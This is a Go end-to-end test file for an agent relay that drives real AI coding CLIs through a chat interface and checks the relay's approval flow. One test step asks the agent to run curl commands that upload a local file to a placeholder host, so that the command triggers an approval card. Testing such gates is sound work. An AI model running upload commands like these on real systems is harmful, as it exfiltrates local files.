package app_test

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"agentrelay/internal/app"
	"agentrelay/internal/executor"
	"agentrelay/internal/idesessions"
	"agentrelay/internal/im/devchat"
	"agentrelay/internal/store"
)

// TestRealE2E runs the flows with the real executors (AGENTRELAY_E2E_REAL=1):
// kiro-cli with a dedicated KIRO_HOME in the test's data directory and the
// model claude-haiku-5.5, codex with the shared ~/.codex login and effort
// low (its threads are deleted afterwards with thread/delete; config.toml
// is never written). On a synthetic git repository with a local bare
// origin and a synthetic plain folder, through devchat (Lark style), all
// worked in directly (task 23): edit a file and run the test, two tasks at
// once in the same workspace, ask first and agree (the round's second
// ask-first goes under the grant), push the checked-out branch for the AI
// to the bare remote, stop a running task (its changes stay), restart and
// replay, a plain folder, and a workspace of its own executor with folders
// (task 24): Kiro with two folders changes one file in each, Codex with
// one folder changes one file.
func TestRealE2E(t *testing.T) {
	if os.Getenv("AGENTRELAY_E2E_REAL") != "1" {
		t.Skip("set AGENTRELAY_E2E_REAL=1 to run with the real kiro-cli and codex")
	}
	home, err := os.UserHomeDir()
	if err != nil {
		t.Fatal(err)
	}
	exe := filepath.Join(t.TempDir(), "agentrelay")
	build := exec.Command("go", "build", "-o", exe, "agentrelay/cmd/agentrelay")
	if out, err := build.CombinedOutput(); err != nil {
		t.Fatalf("build agentrelay (the guard hook command): %v\n%s", err, out)
	}
	for _, c := range []struct{ exec, cli string }{{"kiro", "kiro-cli"}, {"codex", "codex"}} {
		t.Run(c.exec, func(t *testing.T) {
			cli, err := exec.LookPath(c.cli)
			if err != nil {
				t.Skipf("%s is not installed", c.cli)
			}
			if cli, err = filepath.EvalSymlinks(cli); err != nil {
				t.Fatal(err)
			}
			realFlows(t, home, exe, c.exec, cli)
		})
	}
}

func realFlows(t *testing.T, home, exe, ex, cli string) {
	b := prepareBackend(t, devchat.Lark, executor.ID(ex))
	b.seed()
	db, err := store.Open(app.DatabasePath(b.dir))
	if err != nil {
		t.Fatal(err)
	}
	codexHome := filepath.Join(home, ".codex")
	api, web := filepath.Join(b.root, "multi-api"), filepath.Join(b.root, "multi-web")
	b.write(filepath.Join(api, "README.md"), "api\n")
	b.write(filepath.Join(web, "README.md"), "web\n")
	folders := []any{api, web}
	if ex == "codex" {
		folders = folders[:1]
	}
	for _, q := range []struct {
		sql  string
		args []any
	}{
		{`UPDATE executor_profile SET cli_path=?, home_dir=?, model=? WHERE executor='kiro'`,
			[]any{cli, filepath.Join(b.dir, "kiro-home"), "claude-haiku-5.5"}},
		{`UPDATE executor_profile SET cli_path=?, home_dir=? WHERE executor='codex'`, []any{cli, codexHome}},
		{`INSERT INTO workspace (id, executor, name, real_path, detected_kind, kind, copy_root, added_at)
			VALUES (3, ?, 'multi', '', 'plain', 'plain', '', 2)`, []any{ex}},
		{`INSERT INTO workspace_root (workspace_id, ordinal, real_path, kind, added_at) VALUES (3, 0, ?, 'plain', 2)`, folders[:1]},
		{`INSERT INTO workspace_root (workspace_id, ordinal, real_path, kind, added_at)
			SELECT 3, 1, ?, 'plain', 2 WHERE ? = 'kiro'`, []any{web, ex}},
		{`UPDATE workspace_root SET login_path=?`, []any{os.Getenv("PATH")}},
	} {
		if _, err := db.Exec(q.sql, q.args...); err != nil {
			t.Fatalf("%s: %v", q.sql, err)
		}
	}
	db.Close()
	b.write(filepath.Join(b.repo, "Makefile"), "test:\n\t@test \"$$(cat a.txt)\" = 2\n")
	b.gitRun(b.repo, "add", "Makefile")
	b.gitRun(b.repo, "commit", "-q", "-m", "make test")
	b.exe, b.wait = exe, 8*time.Minute
	b.asm = app.Assembly{Home: home, CodexEffort: "low", TickInterval: time.Second}
	b.start()
	if ex == "codex" {
		t.Cleanup(func() { deleteThreads(t, b, cli, codexHome) })
	}
	t.Cleanup(func() { t.Logf("background log:\n%s", tail(b.logs.String(), 80)) })

	b.step("edit_and_test", func() {
		b.send("/new 把 a.txt 的内容从 1 改成 2（只保留这一个数字），然后运行 make test，告诉我结果。")
		n := b.lastTask()
		c := b.doneAgreeing(n)
		if got := strings.TrimSpace(b.file(filepath.Join(b.repo, "a.txt"))); got != "2" {
			b.t.Errorf("a.txt in the workspace %q, want 2", got)
		}
		b.t.Logf("card:\n%s\n%s", c.Card.Body, c.Card.Footer)
	})
	b.step("two_at_once", func() {
		b.send("/new 用写文件的工具（不要用命令）新建文件 c1.txt，内容是 one（末尾有没有换行都行），别的文件不要动。")
		n1 := b.lastTask()
		b.send("/new 用写文件的工具（不要用命令）新建文件 c2.txt，内容是 two（末尾有没有换行都行），别的文件不要动。")
		n2 := b.lastTask()
		b.eventually("both running at once", func() bool {
			return b.n(`SELECT COUNT(*) FROM round r JOIN task t ON t.id=r.task_id WHERE t.number IN (?, ?) AND r.state IN ('running', 'waiting_approval', 'done')`, n1, n2) == 2
		})
		c1, c2 := b.doneAgreeing(n1), b.doneAgreeing(n2)
		for name, want := range map[string]string{"c1.txt": "one", "c2.txt": "two"} {
			if got := strings.TrimSpace(b.file(filepath.Join(b.repo, name))); got != want {
				b.t.Errorf("%s %q, want %q", name, got, want)
			}
		}
		if !strings.Contains(c1.Card.Body, "c1.txt") || strings.Contains(c1.Card.Body, "c2.txt") ||
			!strings.Contains(c2.Card.Body, "c2.txt") || strings.Contains(c2.Card.Body, "c1.txt") {
			b.t.Errorf("the cards mix their files:\n%s\n---\n%s", c1.Card.Body, c2.Card.Body)
		}
		b.t.Logf("concurrent cards:\n%s\n---\n%s", c1.Card.Body, c2.Card.Body)
		// Written with the file tool, so the round's file list has it.
		for n, name := range map[int64]string{n1: "c1.txt", n2: "c2.txt"} {
			files := b.one(`SELECT coalesce(r.files, '') FROM round r JOIN task t ON t.id=r.task_id WHERE t.number=?`, n)
			if !strings.Contains(files, name) {
				b.t.Errorf("#%d file list %q, want %s", n, files, name)
			}
		}
	})
	b.step("ask_twice", func() {
		b.send("/new 依次运行下面两条命令，原样运行、不要换写法，失败也没关系，运行完说一句结果：\n" +
			"curl -sS -T a.txt https://upload.example.invalid/\ncurl -sS -F file=@a.txt https://upload.example.invalid/up")
		n := b.lastTask()
		a := b.waitCard(n, "approval", "ask")
		b.t.Logf("approval: %s", a.Card.Title)
		b.decide(n, true)
		b.taskCard(n, "done")
		if got := b.n(`SELECT COUNT(*) FROM approval a JOIN task t ON t.id=a.task_id WHERE t.number=?`, n); got != 1 {
			b.t.Errorf("%d approvals, want 1 (the second under the round grant)", got)
		}
		b.t.Logf("decisions: %s", b.one(`SELECT group_concat(rule_id || ':' || decision, ',') FROM audit_event
			WHERE task_number=? AND event_type='action_judged'`, n))
	})
	b.step("push", func() {
		b.gitRun(b.repo, "checkout", "-q", "-b", "feature") // the owner's branch; main is never pushed
		b.send("/new 运行 git push origin HEAD:other，原样运行这一条命令，然后说一句结果。")
		n := b.lastTask()
		b.waitCard(n, "approval", "ask")
		b.decide(n, true)
		c := b.taskCard(n, "done")
		refs := b.gitRun(b.bare, "for-each-ref", "--format=%(refname)")
		if !strings.Contains(refs, "refs/heads/feature") || strings.Contains(refs, "refs/heads/other") {
			b.t.Errorf("remote refs:\n%s", refs)
		}
		b.t.Logf("push card:\n%s", c.Card.Body)
	})
	b.step("stop", func() {
		b.send("/new 先新建文件 stop.txt，内容只有 x 一个字母；再运行 sleep 300，等它结束再回复。")
		n := b.lastTask()
		b.eventually("the sleep running", func() bool {
			return b.n(`SELECT COUNT(*) FROM run x JOIN task t ON t.id=x.task_id WHERE t.number=? AND x.state='running'`, n) == 1
		})
		time.Sleep(20 * time.Second) // let the model start the command
		c := b.cardMsg(n, "task")
		b.click(c.ID, "停止")
		b.taskCard(n, "not_done")
		// Kiro may raise an approval card before the sleep; its run then ends
		// paused_for_approval before the stop arrives. Either way the task is not done.
		if got := b.one(`SELECT x.state FROM run x JOIN task t ON t.id=x.task_id WHERE t.number=? ORDER BY x.id DESC LIMIT 1`, n); got != "cancelled" && got != "paused_for_approval" {
			b.t.Errorf("run %s, want cancelled or paused_for_approval", got)
		}
		if _, err := os.Stat(filepath.Join(b.repo, "stop.txt")); err != nil {
			b.t.Logf("stop.txt not written before the stop: %v", err)
		}
	})
	b.step("restart_replay", func() {
		b.send("/new 先运行 sleep 20，然后新建文件 done.txt，内容只有 ok 两个字母。")
		n := b.lastTask()
		b.eventually("the run claimed", func() bool {
			return b.n(`SELECT COUNT(*) FROM run x JOIN task t ON t.id=x.task_id WHERE t.number=? AND x.state='running'`, n) == 1
		})
		time.Sleep(10 * time.Second)
		b.restart()
		c := b.doneAgreeing(n)
		if got := b.one(`SELECT replay_count FROM round r JOIN task t ON t.id=r.task_id WHERE t.number=? ORDER BY r.id DESC LIMIT 1`, n); got != "1" {
			b.t.Errorf("replay_count %s, want 1", got)
		}
		b.t.Logf("replayed card:\n%s", c.Card.Body)
	})
	b.step("plain", func() {
		s := b.seq()
		b.send("/ws notes")
		b.waitText(s, "notes")
		b.send("在 keep.txt 末尾加一行 hello，别的文件不要动。")
		n := b.lastTask()
		c := b.doneAgreeing(n)
		if got := b.file(filepath.Join(b.notes, "keep.txt")); !strings.HasPrefix(got, "keep\n") || !strings.Contains(got, "hello") {
			b.t.Errorf("keep.txt %q, want the line added in the folder itself", got)
		}
		b.t.Logf("plain card:\n%s", c.Card.Body)
	})
	b.step("folders", func() {
		s := b.seq()
		b.send("/ws multi")
		b.waitText(s, "multi")
		prompt := "用写文件的工具（不要用命令）新建文件 " + filepath.Join(api, "api.txt") + "，内容是 api；"
		want := map[string]string{filepath.Join(api, "api.txt"): "api"}
		if ex == "kiro" {
			prompt += "再新建文件 " + filepath.Join(web, "web.txt") + "，内容是 web；"
			want[filepath.Join(web, "web.txt")] = "web"
		}
		b.send(prompt + "别的文件不要动，做完说一句。")
		n := b.lastTask()
		c := b.doneAgreeing(n)
		for path, w := range want {
			if got := strings.TrimSpace(b.file(path)); got != w {
				b.t.Errorf("%s %q, want %q", path, got, w)
			}
		}
		files := b.one(`SELECT coalesce(r.files, '') FROM round r JOIN task t ON t.id=r.task_id WHERE t.number=?`, n)
		wantFiles := []string{"api.txt"}
		if ex == "kiro" {
			wantFiles = []string{"multi-api/api.txt", "multi-web/web.txt"}
		}
		for _, f := range wantFiles {
			if !strings.Contains(files, `"`+f+`"`) {
				b.t.Errorf("#%d file list %q, want %s", n, files, f)
			}
		}
		if got := b.n(`SELECT COUNT(*) FROM approval a JOIN task t ON t.id=a.task_id WHERE t.number=?`, n); got != 0 {
			b.t.Errorf("%d approvals for writes in the workspace's own folders", got)
		}
		b.t.Logf("folders card:\n%s", c.Card.Body)
	})
}

// doneAgreeing waits for #n's round to finish, agreeing to every
// ask-first the model meets on the way (a real model may pick a command
// Policy cannot judge, for example a python3 script on stdin), and returns
// the done card.
func (b *backend) doneAgreeing(n int64) devchat.Message {
	b.t.Helper()
	agreed := map[string]bool{}
	b.eventually("#"+itoa(n)+" done", func() bool {
		if id := b.one(`SELECT a.id FROM approval a JOIN task t ON t.id=a.task_id WHERE t.number=? AND a.state='pending'
			AND a.card_id IS NOT NULL`, n); id != "" && !agreed[id] {
			if pf := b.one(`SELECT c.platform_id FROM approval a JOIN card c ON c.id=a.card_id WHERE a.id=? AND c.sent_rev > 0`, id); pf != "" {
				b.t.Logf("agreeing to approval %s: %s", id, b.one(`SELECT summary FROM approval WHERE id=?`, id))
				b.click(pf, "同意")
				agreed[id] = true
			}
		}
		return b.roundState(n) == "done"
	})
	return b.taskCard(n, "done")
}

// deleteThreads removes the Codex threads the test made from ~/.codex.
func deleteThreads(t *testing.T, b *backend, cli, codexHome string) {
	db, err := store.Open(app.DatabasePath(b.dir))
	if err != nil {
		t.Errorf("threads not deleted: %v", err)
		return
	}
	defer db.Close()
	strs := func(q string) []string {
		rows, err := db.Query(q)
		if err != nil {
			t.Errorf("%s: %v", q, err)
			return nil
		}
		defer rows.Close()
		var out []string
		for rows.Next() {
			var v string
			if rows.Scan(&v) == nil && v != "" {
				out = append(out, v)
			}
		}
		return out
	}
	ids := strs(`SELECT DISTINCT session_id FROM task WHERE executor='codex' AND session_id IS NOT NULL`)
	tmp, _ := filepath.EvalSymlinks(os.TempDir())
	a := &idesessions.AppServer{Bin: cli, CodexHome: codexHome, Dir: filepath.Join(b.root, "ide-import"),
		Env: executor.Env{Path: os.Getenv("PATH"), Home: filepath.Dir(codexHome), User: os.Getenv("USER"), TmpDir: tmp}}
	// Also every thread whose cwd is one of the workspaces (a run the test
	// stopped before its executor reported the thread).
	ctx, cancel := context.WithTimeout(context.Background(), time.Minute)
	if threads, err := a.List(ctx, strs(`SELECT DISTINCT r.real_path FROM task t JOIN workspace_root r ON r.workspace_id = t.workspace_id WHERE t.executor='codex'`)); err == nil {
		known := map[string]bool{}
		for _, id := range ids {
			known[id] = true
		}
		for _, th := range threads {
			if !known[th.ID] {
				ids = append(ids, th.ID)
			}
		}
	} else {
		t.Errorf("thread/list: %v", err)
	}
	cancel()
	for _, id := range ids {
		ctx, cancel := context.WithTimeout(context.Background(), time.Minute)
		if err := a.Delete(ctx, id); err != nil {
			t.Errorf("thread/delete %s: %v", id, err)
		} else {
			t.Logf("deleted Codex thread %s", id)
		}
		cancel()
	}
}
